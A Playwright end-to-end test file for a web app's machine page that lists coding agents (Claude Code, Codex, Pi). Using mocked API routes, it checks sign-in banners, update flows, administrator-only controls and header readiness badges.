import AxeBuilder from "@axe-core/playwright";
import { expect, type Page, test } from "@playwright/test";
import { shot } from "./helpers/real-api.ts";
import { still } from "./helpers/stills.ts";
import {
  MOCK_ORGANIZATION_ID,
  MOCK_PRINCIPAL_ID,
  mockAuthenticatedSession,
} from "./helpers/mock-session.ts";

const MACHINE_ID = "00000000-0000-4000-8000-0000000000a1";
const BINDING_ID = "00000000-0000-4000-8000-0000000000b1";
const json = (body: unknown, status = 200) => ({
  status,
  contentType: "application/json",
  body: JSON.stringify(body),
});

type Binding = {
  id: string;
  componentKey: string;
  provider: string;
  billingRoute: "subscription" | "api_metered" | "local";
  lastCheckedAt: string | null;
  safeProblem: string | null;
  enabled: boolean;
  modelProviderAccountId?: string;
};

type Script = {
  flow: "remote_device" | "remote_browser" | "terminal";
  createState: "pending" | "terminal";
  challenge: unknown;
  instructions: string | null;
  reads: string[];
  expiresAt: string | null;
  failedResult?: Record<string, unknown>;
  canceledResult?: Record<string, unknown>;
};

type World = {
  capabilities: string[];
  bindings: Binding[];
  components: string[];
  reports: Record<string, Record<string, unknown>>;
  maintenance: string[];
  maintenanceCreates: unknown[];
  maintenanceCancels: string[];
  operations: unknown[];
  role: "admin" | "developer";
  canManageOwn: boolean;
  accounts: Account[];
  script: Script;
  createdBindings: unknown[];
  createdAttempts: string[];
  cancels: string[];
  bindingActions: { bindingId: string; action: string }[];
  chosenAccounts: string[];
  failBindingActions: number;
  holdBindingActions: Promise<void> | null;
  reads: number;
  listReads: number;
  /** How many attempt creations answer 500 before they work. */
  failAttempts: number;
  /** When set, an attempt creation answers only once this settles. */
  hold: Promise<void> | null;
  status: "online" | "revoked";
  /** Checks the server reports as failed: the machine then needs attention. */
  failedChecks: { checkId: string; reason: string | null }[];
  checks?: {
    checkId: string;
    componentKey: null;
    result: "pass";
    reason: null;
    observedAt: string;
  }[];
};

const AGENT_KEYS: Record<string, string> = {
  "harness.claude": "claude_code",
  "harness.codex": "codex",
  "harness.pi": "pi",
};

const inMinutes = (minutes: number) =>
  new Date(Date.now() + minutes * 60_000).toISOString();

function script(over: Partial<Script> = {}): Script {
  return {
    flow: "remote_device",
    createState: "pending",
    challenge: {
      verificationUri: "https://claude.ai/device",
      userCode: "ABCD-EFGH",
    },
    instructions: null,
    reads: ["challenge_issued"],
    expiresAt: inMinutes(10),
    ...over,
  };
}

const updateOperation = (
  phase: string,
  over: Record<string, unknown> = {},
  key = "harness.claude",
) => ({
  id: "00000000-0000-4000-8000-00000000e0a1",
  workerHostId: MACHINE_ID,
  verb: "update_component",
  componentKey: key,
  targetVersion: "2.2.0",
  targetDigest: null,
  requestedBy: "00000000-0000-4000-8000-0000000000a2",
  expectedInventoryRevision: 1,
  expectedCredentialGeneration: 1,
  capturedDesiredMode: "accepting",
  phase,
  deadlineAt: inMinutes(30),
  expiresAt: inMinutes(60),
  result: null,
  createdAt: new Date().toISOString(),
  updatedAt: new Date().toISOString(),
  version: 1,
  ...over,
});

const behind = {
  signIn: "signed_in",
  actualVersion: "2.1.50",
  availableVersion: "2.2.0",
  installOwner: "bakery",
};

function world(over: Partial<World> = {}): World {
  return {
    capabilities: ["git", "shell", "web", "model", "claude"],
    bindings: [],
    components: ["harness.claude"],
    reports: {},
    maintenance: ["succeeded"],
    maintenanceCreates: [],
    maintenanceCancels: [],
    operations: [],
    role: "admin",
    canManageOwn: false,
    accounts: [],
    script: script(),
    createdBindings: [],
    createdAttempts: [],
    cancels: [],
    bindingActions: [],
    chosenAccounts: [],
    failBindingActions: 0,
    holdBindingActions: null,
    reads: 0,
    listReads: 0,
    failAttempts: 0,
    hold: null,
    status: "online",
    failedChecks: [],
    ...over,
  };
}

type Account = {
  id: string;
  ownerPrincipalId: string;
  plan: string | null;
  displayIdentity: string;
  lastCheckedAt: string | null;
};

const accountWire = (a: Account) => ({
  id: a.id,
  provider: "anthropic",
  ownerPrincipalId: a.ownerPrincipalId,
  kind: "subscription",
  plan: a.plan,
  billingRoute: "subscription",
  displayIdentity: a.displayIdentity,
  verifiedAt: a.lastCheckedAt,
  authState: "signed_in",
  lastCheckedAt: a.lastCheckedAt,
  quotaSource: null,
  quotaRemaining: null,
  quotaObservedAt: null,
});

const binding = (over: Partial<Binding> = {}): Binding => ({
  id: BINDING_ID,
  componentKey: "harness.claude",
  provider: "anthropic",
  billingRoute: "subscription",
  lastCheckedAt: null,
  safeProblem: null,
  enabled: true,
  ...over,
});

const wire = (b: Binding) => ({
  id: b.id,
  workerHostId: MACHINE_ID,
  componentKey: b.componentKey,
  provider: b.provider,
  billingRoute: b.billingRoute,
  paymentMethodSupported: true,
  enabled: b.enabled,
  authMode: "host_native",
  credentialLocation: "harness_host",
  modelProviderAccountId: b.modelProviderAccountId ?? null,
  authGeneration: 1,
  lastCheckedAt: b.lastCheckedAt,
  safeProblem: b.safeProblem,
});

function workerBody(w: World) {
  return {
    id: MACHINE_ID,
    principalId: "00000000-0000-4000-8000-0000000000a2",
    name: "fixture-host",
    os: "linux",
    architecture: "x86_64",
    capabilities: w.capabilities,
    ...(w.checks ? { checks: w.checks } : {}),
    toolchainVersions: {},
    slots: 2,
    status: w.status,
    desiredMode: w.status === "revoked" ? "revoked" : "accepting",
    connectivity: "online",
    readiness: w.failedChecks.length > 0 ? "needs_attention" : "ready",
    readinessReason: w.failedChecks.length > 0 ? "check_failed" : null,
    failedCheckIds: w.failedChecks.map((check) => check.checkId),
    lastHeartbeatAt: new Date().toISOString(),
    activeAttemptCount: 0,
    credentialGeneration: 1,
    archivedAt: null,
    cleanup: { state: "not_requested", requestedAt: null, confirmedAt: null },
    createdAt: "2026-01-01T00:00:00.000Z",
    updatedAt: "2026-01-01T00:00:00.000Z",
    version: 1,
  };
}

async function open(page: Page, w: World, path = `/machines/${MACHINE_ID}`) {
  await mockAuthenticatedSession(page);
  await page.route(
    `**/v1/organizations/${MOCK_ORGANIZATION_ID}/effective-access`,
    (route) =>
      route.fulfill(json({
        organizationId: MOCK_ORGANIZATION_ID,
        role: w.role,
        capabilities: w.canManageOwn ? ["providerAccount:manageOwn"] : [],
      })),
  );
  await page.route("**/v1/model-provider-accounts**", (route) =>
    route.fulfill(
      json({ items: w.accounts.map(accountWire), nextCursor: null }),
    ));
  await page.route(`**/v1/workers/${MACHINE_ID}/**`, (route) => {
    const url = new URL(route.request().url());
    const method = route.request().method();
    const path = url.pathname;
    if (path.endsWith("/dispatch-blockers")) {
      return route.fulfill(json({
        workerHostId: MACHINE_ID,
        reason: w.failedChecks.length > 0 ? "check_failed" : null,
        connectivity: "online",
        allBlocked: false,
        blockedCapabilities: w.failedChecks.length > 0 ? ["model"] : [],
        failedChecks: w.failedChecks,
        credentialGeneration: 1,
        inventoryRevision: 1,
        meteredModelReady: false,
      }));
    }
    if (path.endsWith("/components")) {
      return route.fulfill(json({
        items: w.components.map((key, index) => ({
          id: `00000000-0000-4000-8000-0000000000c${index}`,
          componentKey: key,
          paymentMethods: key === "harness.pi"
            ? ["api_metered", "local"]
            : ["subscription", "api_metered"],
          kind: "harness",
          actualVersion: "1.0.0",
          actualDigest: null,
          installOwner: "external",
          adapterVersion: "1",
          availableVersion: null,
          channel: null,
          observedAt: "2026-01-01T00:00:00.000Z",
          maintenanceSupport: null,
          agentKey: AGENT_KEYS[key] ?? null,
          signIn: "signed_out",
          support: "supported",
          supportedRange: ">=1.0.0",
          ...w.reports[key],
        })),
        nextCursor: null,
      }));
    }
    const canceled = path.match(/\/maintenance\/([^/]+)\/cancel/);
    if (method === "GET" && path.endsWith("/maintenance")) {
      return route.fulfill(json({ items: w.operations, nextCursor: null }));
    }
    if (path.includes("/maintenance")) {
      if (canceled && method === "POST") {
        w.maintenanceCancels.push(canceled[1]!);
      } else if (method === "POST") {
        const body = route.request().postDataJSON() as {
          verb: string;
          componentKey?: string;
          targetVersion?: string;
        };
        w.maintenanceCreates.push(body);
        if (body.verb === "update_component") {
          w.operations.unshift(updateOperation("waiting_for_idle", {
            componentKey: body.componentKey,
            targetVersion: body.targetVersion,
          }));
        }
      }
      const phase = w.maintenance.length > 1
        ? w.maintenance.shift()!
        : w.maintenance[0]!;
      return route.fulfill(json({
        id: "00000000-0000-4000-8000-00000000e001",
        workerHostId: MACHINE_ID,
        verb: "refresh_inventory",
        componentKey: null,
        targetVersion: null,
        targetDigest: null,
        requestedBy: "00000000-0000-4000-8000-0000000000a2",
        expectedInventoryRevision: 1,
        expectedCredentialGeneration: 1,
        capturedDesiredMode: "accepting",
        phase,
        deadlineAt: inMinutes(5),
        expiresAt: inMinutes(5),
        result: null,
        createdAt: "2026-01-01T00:00:00.000Z",
        updatedAt: "2026-01-01T00:00:00.000Z",
        version: 1,
      }, method === "POST" ? 201 : 200));
    }
    const bindingAction = path.match(
      /\/provider-bindings\/([^/]+)\/(checks|sign-outs|account-choices)$/,
    );
    if (bindingAction && method === "POST") {
      return (async () => {
        const bindingId = bindingAction[1]!;
        const action = bindingAction[2]!;
        w.bindingActions.push({ bindingId, action });
        if (w.holdBindingActions) await w.holdBindingActions;
        const target = w.bindings.find((entry) => entry.id === bindingId);
        if (w.failBindingActions > 0 || !target) {
          w.failBindingActions = Math.max(0, w.failBindingActions - 1);
          return route.fulfill({
            status: 500,
            contentType: "application/problem+json",
            body: JSON.stringify({
              type: "https://bakery.example/problems/internal",
              title: "Internal error",
              status: 500,
              code: "INTERNAL_ERROR",
              retryable: true,
              detail: "Try again.",
              requestId: "00000000-0000-4000-8000-00000000f003",
              traceId: "00000000000000000000000000000003",
            }),
          });
        }
        if (action === "account-choices") {
          const body = route.request().postDataJSON() as {
            modelProviderAccountId: string;
          };
          target.modelProviderAccountId = body.modelProviderAccountId;
          target.safeProblem = "not_signed_in";
          target.lastCheckedAt = null;
          w.chosenAccounts.push(body.modelProviderAccountId);
        } else if (action === "sign-outs") {
          target.safeProblem = "signed_out";
          w.reports[target.componentKey] = {
            ...w.reports[target.componentKey],
            signIn: "signed_out",
          };
        } else {
          target.lastCheckedAt = "2026-11-30T10:00:00.000Z";
        }
        return route.fulfill(json(wire(target)));
      })();
    }
    if (path.endsWith("/provider-bindings") && method === "POST") {
      const body = route.request().postDataJSON() as Record<string, string>;
      w.createdBindings.push(body);
      const made = binding({
        componentKey: body.componentKey,
        provider: body.provider,
        billingRoute: body.billingRoute as "subscription" | "api_metered",
      });
      w.bindings.push(made);
      return route.fulfill(json(wire(made), 201));
    }
    if (path.endsWith("/provider-bindings")) {
      w.listReads += 1;
      if (w.role !== "admin" && !w.canManageOwn) {
        return route.fulfill({
          status: 403,
          contentType: "application/problem+json",
          body: JSON.stringify({
            type: "https://bakery.example/problems/forbidden",
            title: "Forbidden",
            status: 403,
            code: "AUTH_FORBIDDEN",
            retryable: false,
            detail: "Admins only.",
            requestId: "00000000-0000-4000-8000-00000000f001",
            traceId: "00000000000000000000000000000001",
          }),
        });
      }
      return route.fulfill(
        json({ items: w.bindings.map(wire), nextCursor: null }),
      );
    }
    if (path.endsWith("/auth-attempts") && method === "POST") {
      return (async () => {
        if (w.failAttempts > 0) {
          w.failAttempts -= 1;
          return route.fulfill({
            status: 500,
            contentType: "application/problem+json",
            body: JSON.stringify({
              type: "https://bakery.example/problems/internal",
              title: "Internal error",
              status: 500,
              code: "INTERNAL_ERROR",
              retryable: true,
              detail: "Try again.",
              requestId: "00000000-0000-4000-8000-00000000f002",
              traceId: "00000000000000000000000000000002",
            }),
          });
        }
        if (w.hold) await w.hold;
        const id = `00000000-0000-4000-8000-00000000d${
          String(w.createdAttempts.length).padStart(3, "0")
        }`;
        w.createdAttempts.push(id);
        w.reads = 0;
        return route.fulfill(json({
          authAttemptId: id,
          flow: w.script.flow,
          state: w.script.createState,
          challenge: w.script.challenge,
          instructions: w.script.instructions,
          expiresAt: w.script.expiresAt ?? inMinutes(10),
        }, 201));
      })();
    }
    if (path.includes("/auth-attempts/") && method === "PATCH") {
      w.cancels.push(path.split("/").pop()!);
      return route.fulfill(
        json(attempt(w, "canceled", path.split("/").pop()!)),
      );
    }
    if (path.includes("/auth-attempts/")) {
      const id = path.split("/").pop()!;
      const states = w.script.reads;
      const state = states[Math.min(w.reads, states.length - 1)]!;
      w.reads += 1;
      if (state === "completed") {
        w.bindings = w.bindings.map((entry) => ({
          ...entry,
          lastCheckedAt: new Date().toISOString(),
          safeProblem: null,
        }));
      }
      return route.fulfill(json(attempt(w, state, id)));
    }
    return route.fulfill(json({ items: [], nextCursor: null }));
  });
  await page.route(
    (url) => url.pathname === `/v1/workers/${MACHINE_ID}`,
    (route) => route.fulfill(json(workerBody(w))),
  );
  await page.goto(path);
}

function attempt(w: World, state: string, id: string) {
  return {
    id,
    bindingId: BINDING_ID,
    workerHostId: MACHINE_ID,
    flow: w.script.flow,
    state,
    expiresAt: w.script.expiresAt ?? inMinutes(10),
    challenge: null,
    result: state === "failed"
      ? w.script.failedResult ?? null
      : state === "canceled"
      ? w.script.canceledResult ?? null
      : null,
  };
}

const row = (page: Page, agent: string) =>
  page.getByTestId(`coding-agent-${agent}`);
const banner = (page: Page) => page.getByTestId("agent-banner");
const dialog = (page: Page) => page.getByTestId("agent-sign-in");
const continueSignIn = (page: Page) =>
  dialog(page).getByRole("button", { name: "Continue" }).click();
const startSignIn = async (page: Page, agent = "claude") => {
  const line = page.getByTestId(`account-${agent}`);
  if (!(await line.isVisible())) {
    await banner(page).getByRole("button", {
      name: "Go to Accounts",
      exact: true,
    }).click();
  }
  await line.getByRole("button", { name: /^Sign in/ }).click();
};
const header = (page: Page) => page.locator(".bakery-page-header");

/** One agent in each badge state: Claude Code ready, Codex signed out, Pi not checked. */
const threeStates = () =>
  world({
    capabilities: ["git", "claude", "codex", "pi"],
    components: ["harness.claude", "harness.codex", "harness.pi"],
    bindings: [
      binding({ lastCheckedAt: "2026-11-14T00:00:00.000Z" }),
      binding({
        id: "00000000-0000-4000-8000-0000000000b2",
        componentKey: "harness.codex",
        provider: "openai",
        safeProblem: "AUTH",
      }),
      binding({
        id: "00000000-0000-4000-8000-0000000000b3",
        componentKey: "harness.pi",
        provider: "pi",
      }),
    ],
  });

test.describe("the Coding agents rows", () => {
  test("an agent with no way to sign in yet: one row, one banner, one Sign in", async ({ page }) => {
    const w = world();
    await open(page, w);
    await expect(row(page, "claude")).toContainText("Claude Code");
    await expect(
      row(page, "claude").getByText("Not signed in", { exact: true }),
    )
      .toBeVisible();
    await expect(row(page, "claude")).toContainText(
      "Claude Code work waits here until it is signed in.",
    );
    await expect(row(page, "claude")).toContainText("1.0.0");
    await expect(header(page).locator('[data-ui-component="badge"]'))
      .toHaveCount(1);
    await expect(
      row(page, "claude").getByRole("button", { name: "Sign in", exact: true }),
    ).toHaveCount(0);
    await expect(row(page, "claude").getByRole("button", { name: "Check" }))
      .toHaveCount(0);
    await expect(banner(page)).toContainText(
      "Claude Code is not signed in yet.",
    );
    await expect(banner(page)).toContainText(
      "Sign in with a Claude Code subscription on this machine so it can take Claude Code work.",
    );
    await expect(
      banner(page).getByRole("button", { name: "Go to Accounts", exact: true }),
    ).toBeVisible();
    await expect(page.getByText("Paying with an API key is not available yet."))
      .toHaveCount(0);
    await shot(page, "machine-agents-banner-not-signed-in");
    // Nothing of the server's vocabulary reaches the screen.
    const text = (await page.getByTestId("machine-agents").innerText())
      .toLowerCase();
    for (
      const word of [
        "binding",
        "provider",
        "billing",
        "route",
        "auth mode",
        "harness",
      ]
    ) {
      expect(text).not.toContain(word);
    }
    // No API-key or local-model card: there is nothing to choose between.
    await expect(
      page.getByText(
        /An API key stored in Bakery|A model running on this machine/,
      ),
    ).toHaveCount(0);
  });

  test("an agent the machine has not reported is checking, with nothing to press", async ({ page }) => {
    await open(page, world({ components: [] }));
    await expect(banner(page)).toContainText(
      "Bakery has not heard from Claude Code on this machine yet. You can sign in here when it has.",
    );
    await expect(row(page, "claude").getByText("Checking", { exact: true }))
      .toBeVisible();
    await expect(row(page, "claude")).toContainText(
      "Bakery is checking its version and sign-in.",
    );
    await expect(row(page, "claude").getByRole("button")).toHaveCount(0);
    await expect(banner(page).getByRole("button")).toHaveCount(0);
    await shot(page, "machine-agents-not-heard");
  });

  test("only the agents the machine found have rows", async ({ page }) => {
    await open(
      page,
      world({
        capabilities: ["git", "shell", "web", "model", "claude", "codex"],
        components: ["harness.claude"],
      }),
    );
    await expect(row(page, "claude")).toBeVisible();
    await expect(row(page, "codex")).toHaveCount(0);
  });

  test("a row that cannot take work says why", async ({ page }) => {
    await open(
      page,
      world({
        capabilities: ["git", "claude", "codex", "pi"],
        components: ["harness.claude", "harness.codex", "harness.pi"],
        reports: {
          "harness.claude": {
            signIn: "signed_in",
            support: "unsupported",
            supportedRange: ">=2.0.0",
          },
          "harness.codex": { signIn: "signed_in", actualVersion: "unknown" },
          "harness.pi": { signIn: "signed_in", availableVersion: "1.1.0" },
        },
      }),
    );
    await expect(row(page, "claude")).toContainText("Unsupported version");
    await expect(row(page, "claude")).toContainText(
      "Bakery supports 2.0.0 and later. Claude Code work does not start here.",
    );
    await expect(row(page, "codex")).toContainText("Unknown");
    await expect(row(page, "codex")).toContainText(
      "Bakery could not read its version, so its work does not start here.",
    );
    await expect(row(page, "pi")).toContainText("Update available");
    await expect(row(page, "pi")).toContainText("1.1.0 is out");
    await expect(
      page.getByTestId("machine-agents").getByRole("table")
        .getByRole("button"),
    ).toHaveCount(1);
    await expect(
      row(page, "pi").getByRole("button", { name: "Update Pi to 1.1.0" }),
    )
      .toBeVisible();
    await shot(page, "machine-agents-cannot-work");
  });

  test("a machine with no coding agent says what to install", async ({ page }) => {
    await open(page, world({ capabilities: ["git"], components: [] }));
    const section = page.getByTestId("machine-agents");
    await expect(section).toContainText("No coding agents found");
    await expect(section).toContainText(
      "Install Claude Code, Codex or Pi on fixture-host. Bakery looks for them every 15 minutes.",
    );
    await expect(section.getByRole("button", { name: "Check now" }))
      .toBeVisible();
  });

  test("ready and signed out each have their badge, and an unreadable sign-in is said", async ({ page }) => {
    const w = threeStates();
    w.reports = { "harness.pi": { signIn: "unknown" } };
    await open(page, w);
    await expect(row(page, "claude").getByText("Ready", { exact: true }))
      .toBeVisible();
    await expect(row(page, "claude").getByRole("button")).toHaveCount(0);
    await expect(row(page, "codex").getByText("Not signed in", { exact: true }))
      .toBeVisible();
    await expect(row(page, "codex").getByRole("button")).toHaveCount(0);
    await expect(row(page, "pi").getByText("Ready", { exact: true }))
      .toBeVisible();
    await expect(row(page, "pi")).toContainText(
      "Bakery can't check whether it is signed in",
    );
    await expect(row(page, "pi").getByRole("button")).toHaveCount(0);
    await expect(banner(page)).toHaveCount(1);
    await expect(banner(page)).toContainText(
      "Codex is signed out on this machine.",
    );
    await expect(banner(page)).toContainText(
      "Work that needs Codex is waiting. Other work continues.",
    );
    await expect(
      banner(page).getByRole("button", { name: "Go to Accounts", exact: true }),
    )
      .toBeVisible();
    await expect(header(page).getByText("Needs attention", { exact: true }))
      .toHaveCount(1);
    await expect(header(page).getByText("Ready", { exact: true })).toHaveCount(
      0,
    );
    await shot(page, "machine-agents-rows");
    const axe = await new AxeBuilder({ page }).include(
      '[data-testid="machine-agents"]',
    ).analyze();
    expect(axe.violations).toEqual([]);
  });

  test("an administrator-only note replaces the buttons for anyone else, and nothing is asked of the server", async ({ page }) => {
    const w = world({ role: "developer" });
    await open(page, w);
    await expect(page.getByTestId("machine-agents")).toContainText(
      "Only administrators can sign coding agents in or update them.",
    );
    await expect(row(page, "claude").getByRole("button")).toHaveCount(0);
    await expect(page.getByRole("button", { name: "Check now" })).toHaveCount(
      0,
    );
    await expect(banner(page)).toHaveCount(0);
    expect(w.listReads).toBe(0);
  });

  test("an agent with a newer version offers Update; the dialog says what waits, and Update asks for it", async ({ page }) => {
    const w = world({ reports: { "harness.claude": behind } });
    await open(page, w);
    await expect(row(page, "claude")).toContainText("Update available");
    await row(page, "claude").getByRole("button", {
      name: "Update Claude Code to 2.2.0",
    }).click();
    const confirm = page.getByRole("alertdialog", {
      name: "Update Claude Code to 2.2.0?",
    });
    await expect(confirm).toContainText("No new work starts on");
    await expect(confirm).not.toContainText(
      "installed on this machine without Bakery",
    );
    await shot(page, "machine-agents-update-confirm");
    await confirm.getByRole("button", { name: "Update", exact: true }).click();
    await expect.poll(() => w.maintenanceCreates).toEqual([{
      verb: "update_component",
      componentKey: "harness.claude",
      targetVersion: "2.2.0",
    }]);
    await expect(row(page, "claude")).toContainText("Updating");
    await expect(row(page, "claude").getByRole("button")).toHaveCount(0);
  });

  test("an agent Bakery did not install says so in the dialog before it updates it", async ({ page }) => {
    await open(
      page,
      world({
        reports: { "harness.claude": { ...behind, installOwner: "external" } },
      }),
    );
    await row(page, "claude").getByRole("button", {
      name: "Update Claude Code to 2.2.0",
    }).click();
    await expect(page.getByRole("alertdialog")).toContainText(
      "Claude Code was installed on this machine without Bakery. Updating it lets Bakery update this copy from now on.",
    );
  });

  test("a queued update says it waits for running work and offers nothing else", async ({ page }) => {
    await open(
      page,
      world({
        reports: { "harness.claude": behind },
        operations: [updateOperation("waiting_for_idle")],
      }),
    );
    await expect(row(page, "claude")).toContainText("Updating");
    await expect(row(page, "claude")).toContainText(
      "Installs 2.2.0 once Claude Code work here finishes. New Claude Code work waits; other agents keep working.",
    );
    await expect(row(page, "claude").getByRole("button")).toHaveCount(0);
    await shot(page, "machine-agents-updating-waiting");
  });

  test("an update that is running says what it installs", async ({ page }) => {
    await open(
      page,
      world({
        reports: { "harness.claude": behind },
        operations: [updateOperation("applying")],
      }),
    );
    await expect(row(page, "claude")).toContainText("Updating");
    await expect(row(page, "claude")).toContainText("Installing 2.2.0…");
    await expect(row(page, "claude").getByRole("button")).toHaveCount(0);
  });

  test("a failed update says why, that the agent still takes work, and Try again asks for it once more", async ({ page }) => {
    const w = world({
      reports: { "harness.claude": behind },
      operations: [
        updateOperation("failed", {
          result: { reason: "update_failed", diagnostic: "disk is full" },
        }),
      ],
    });
    await open(page, w);
    await expect(row(page, "claude")).toContainText("Update failed");
    await expect(row(page, "claude")).toContainText(
      "The updater stopped: disk is full",
    );
    await expect(row(page, "claude")).toContainText(
      "Claude Code still takes work.",
    );
    await shot(page, "machine-agents-update-failed");
    await row(page, "claude").getByRole("button", {
      name: "Try updating Claude Code again",
    }).click();
    await page.getByRole("alertdialog").getByRole("button", {
      name: "Update",
      exact: true,
    }).click();
    await expect.poll(() => w.maintenanceCreates).toEqual([{
      verb: "update_component",
      componentKey: "harness.claude",
      targetVersion: "2.2.0",
    }]);
    expect(w.maintenanceCancels).toEqual([]);
  });

  test("each way an update ends is told in its own words", async ({ page }) => {
    const reasons: [string, string][] = [
      ["version_mismatch", "After the update it still reads 2.1.50."],
      [
        "unsupported_after_update",
        "The new version, 2.1.50, is not supported. Bakery supports 1.0.0 and later.",
      ],
      ["something_else", "Claude Code was not updated."],
    ];
    for (const [reason, sentence] of reasons) {
      await open(
        page,
        world({
          reports: {
            "harness.claude": { ...behind, supportedRange: ">=1.0.0" },
          },
          operations: [updateOperation("failed", { result: { reason } })],
        }),
      );
      await expect(row(page, "claude")).toContainText(sentence);
    }
  });

  test("an update that waited 30 minutes for a busy agent is stuck, and Try again cancels it first", async ({ page }) => {
    const w = world({
      reports: { "harness.claude": behind },
      operations: [
        updateOperation("needs_attention", {
          result: { reason: "idle_wait_exceeded" },
        }),
      ],
    });
    await open(page, w);
    await expect(row(page, "claude")).toContainText(
      "Claude Code was still busy after 30 minutes, so nothing changed.",
    );
    await row(page, "claude").getByRole("button", {
      name: "Try updating Claude Code again",
    }).click();
    await page.getByRole("alertdialog").getByRole("button", {
      name: "Update",
      exact: true,
    }).click();
    await expect.poll(() => w.maintenanceCancels).toEqual([
      "00000000-0000-4000-8000-00000000e0a1",
    ]);
    await expect.poll(() => w.maintenanceCreates).toHaveLength(1);
  });

  test("an update of one agent leaves the other's row with its own Update", async ({ page }) => {
    await open(
      page,
      world({
        capabilities: ["git", "claude", "codex"],
        components: ["harness.claude", "harness.codex"],
        reports: { "harness.claude": behind, "harness.codex": behind },
        operations: [updateOperation("applying", {}, "harness.codex")],
      }),
    );
    await expect(
      row(page, "claude").getByRole("button", {
        name: "Update Claude Code to 2.2.0",
      }),
    ).toBeVisible();
    await expect(row(page, "claude")).not.toContainText("Installing");
    await expect(row(page, "codex")).toContainText("Installing 2.2.0…");
    await expect(row(page, "codex").getByRole("button")).toHaveCount(0);
  });

  test("a retired machine draws no coding agents and nothing is asked of the administrators' list", async ({ page }) => {
    const w = world({ status: "revoked" });
    await open(page, w);
    await expect(page.getByTestId("machine-detail-page")).toBeVisible();
    await expect(page.getByTestId("machine-agents")).toHaveCount(0);
    await expect(row(page, "claude")).toHaveCount(0);
    await page.waitForTimeout(500);
    expect(w.listReads).toBe(0);
  });

  test("the machine's software is one entry by agent name and version, in no internal words", async ({ page }) => {
    await open(page, threeStates());
    await page.getByRole("tab", { name: "Checks and software" }).click();
    const software = page.getByTestId("machine-software");
    await expect(software).toHaveCount(1);
    await expect(software).toContainText("Software");
    for (const name of ["Claude Code", "Codex", "Pi"]) {
      await expect(
        software.locator("tr, [role=listitem]").filter({ hasText: name }),
      ).toContainText("1.0.0");
    }
    await expect(software).not.toContainText("harness");
    await expect(software).not.toContainText("external");
  });

  test("failed checks that are only an agent's sign-in are that agent's banner, and the check still lists", async ({ page }) => {
    await open(
      page,
      world({
        bindings: [binding({ safeProblem: "AUTH" })],
        failedChecks: [
          { checkId: "capability:model", reason: "claude: not signed in" },
        ],
      }),
    );
    // One problem, one banner: the agent's own, not the generic failed-checks one.
    await expect(banner(page)).toHaveCount(1);
    await expect(banner(page)).toContainText(
      "Claude Code is signed out on this machine.",
    );
    await expect(
      banner(page).getByRole("button", { name: "Go to Accounts", exact: true }),
    )
      .toBeVisible();
    // No other coding agent here is Ready, so it does not say other work continues.
    await expect(banner(page)).toContainText(
      "Work that needs Claude Code is waiting.",
    );
    await expect(banner(page)).not.toContainText("Other work continues.");
    await expect(page.getByTestId("machine-problem-banner")).toHaveCount(0);
    await page.getByRole("tab", { name: "Checks and software" }).click();
    const checks = page.getByTestId("machine-checks");
    await expect(checks).toContainText("Model access");
    await expect(checks).toContainText("claude: not signed in");
    await expect(header(page).getByText("Needs attention", { exact: true }))
      .toHaveCount(1);
    await shot(page, "machine-agents-banner-model-check");
  });

  test("the banner says other work continues only when another coding agent on the machine is Ready", async ({ page }) => {
    // Codex signed out with Claude Code not checked: nothing else is Ready.
    await open(
      page,
      world({
        capabilities: ["git", "claude", "codex"],
        components: ["harness.claude", "harness.codex"],
        reports: {
          "harness.claude": { signIn: "signed_in", support: "unsupported" },
        },
        bindings: [
          binding(),
          binding({
            id: "00000000-0000-4000-8000-0000000000b2",
            componentKey: "harness.codex",
            provider: "openai",
            safeProblem: "AUTH",
          }),
        ],
      }),
    );
    await expect(banner(page)).toContainText(
      "Work that needs Codex is waiting.",
    );
    await expect(banner(page)).not.toContainText("Other work continues.");
  });

  test("a model check of an agent never signed in is that agent's banner too", async ({ page }) => {
    await open(
      page,
      world({
        failedChecks: [
          {
            checkId: "capability:model:claude",
            reason: "claude: not signed in",
          },
        ],
      }),
    );
    await expect(banner(page)).toContainText(
      "Claude Code is not signed in yet.",
    );
    await expect(page.getByTestId("machine-problem-banner")).toHaveCount(0);
  });

  test("when any other check failed too, the failed-checks banner wins and the agent's banner is not shown", async ({ page }) => {
    await open(
      page,
      world({
        bindings: [binding({ safeProblem: "AUTH" })],
        failedChecks: [
          { checkId: "capability:model", reason: "claude: not signed in" },
          { checkId: "disk_threshold", reason: "free space 2% (limit 10%)" },
        ],
      }),
    );
    await expect(page.getByTestId("machine-problem-banner")).toBeVisible();
    await expect(banner(page)).toHaveCount(0);
  });

  test("a failed model check of an agent that is signed in is not an agent's banner", async ({ page }) => {
    await open(
      page,
      world({
        bindings: [binding({ lastCheckedAt: "2026-11-14T00:00:00.000Z" })],
        failedChecks: [
          { checkId: "capability:model:claude", reason: "model unreachable" },
        ],
      }),
    );
    await expect(page.getByTestId("machine-problem-banner")).toBeVisible();
    await expect(banner(page)).toHaveCount(0);
  });

  test("a failed-check id that is not a string cannot take the page down", async ({ page }) => {
    const w = world({
      bindings: [binding({ safeProblem: "AUTH" })],
      failedChecks: [
        { checkId: "capability:model", reason: "claude: not signed in" },
      ],
    });
    // Broken data from the server: ids that are not strings.
    await open(page, w);
    await page.route(
      (url) => url.pathname === `/v1/workers/${MACHINE_ID}`,
      (route) =>
        route.fulfill(json({
          ...workerBody(w),
          failedCheckIds: [123, null, {}, "capability:model"],
        })),
    );
    await page.reload();
    await expect(page.getByTestId("machine-detail-page")).toBeVisible();
    await expect(row(page, "claude")).toBeVisible();
    // Not read as an agent's sign-in: the generic banner is what shows.
    await expect(banner(page)).toHaveCount(0);
    await expect(page.getByTestId("machine-problem-banner")).toBeVisible();
  });

  test("the header reads Ready only when every agent is signed in, and the machine's own reading wins otherwise", async ({ page }) => {
    await open(
      page,
      world({
        bindings: [binding({ lastCheckedAt: "2026-11-14T00:00:00.000Z" })],
      }),
    );
    await expect(header(page).getByText("Ready", { exact: true }))
      .toBeVisible();
    await expect(header(page).getByText("Needs attention")).toHaveCount(0);
    await shot(page, "machine-page-ready-signed-in");
  });

  test("for anyone but an administrator a signed-in agent leaves the header Ready", async ({ page }) => {
    await open(
      page,
      world({
        role: "developer",
        reports: { "harness.claude": { signIn: "signed_in" } },
      }),
    );
    await expect(header(page).getByText("Ready", { exact: true }))
      .toBeVisible();
  });

  test("the header agrees with a signed-out row for anyone but an administrator", async ({ page }) => {
    await open(page, world({ role: "developer" }));
    await expect(row(page, "claude")).toContainText("Not signed in");
    await expect(header(page).getByText("Needs attention")).toBeVisible();
    await expect(header(page).getByText("Ready", { exact: true })).toHaveCount(
      0,
    );
  });

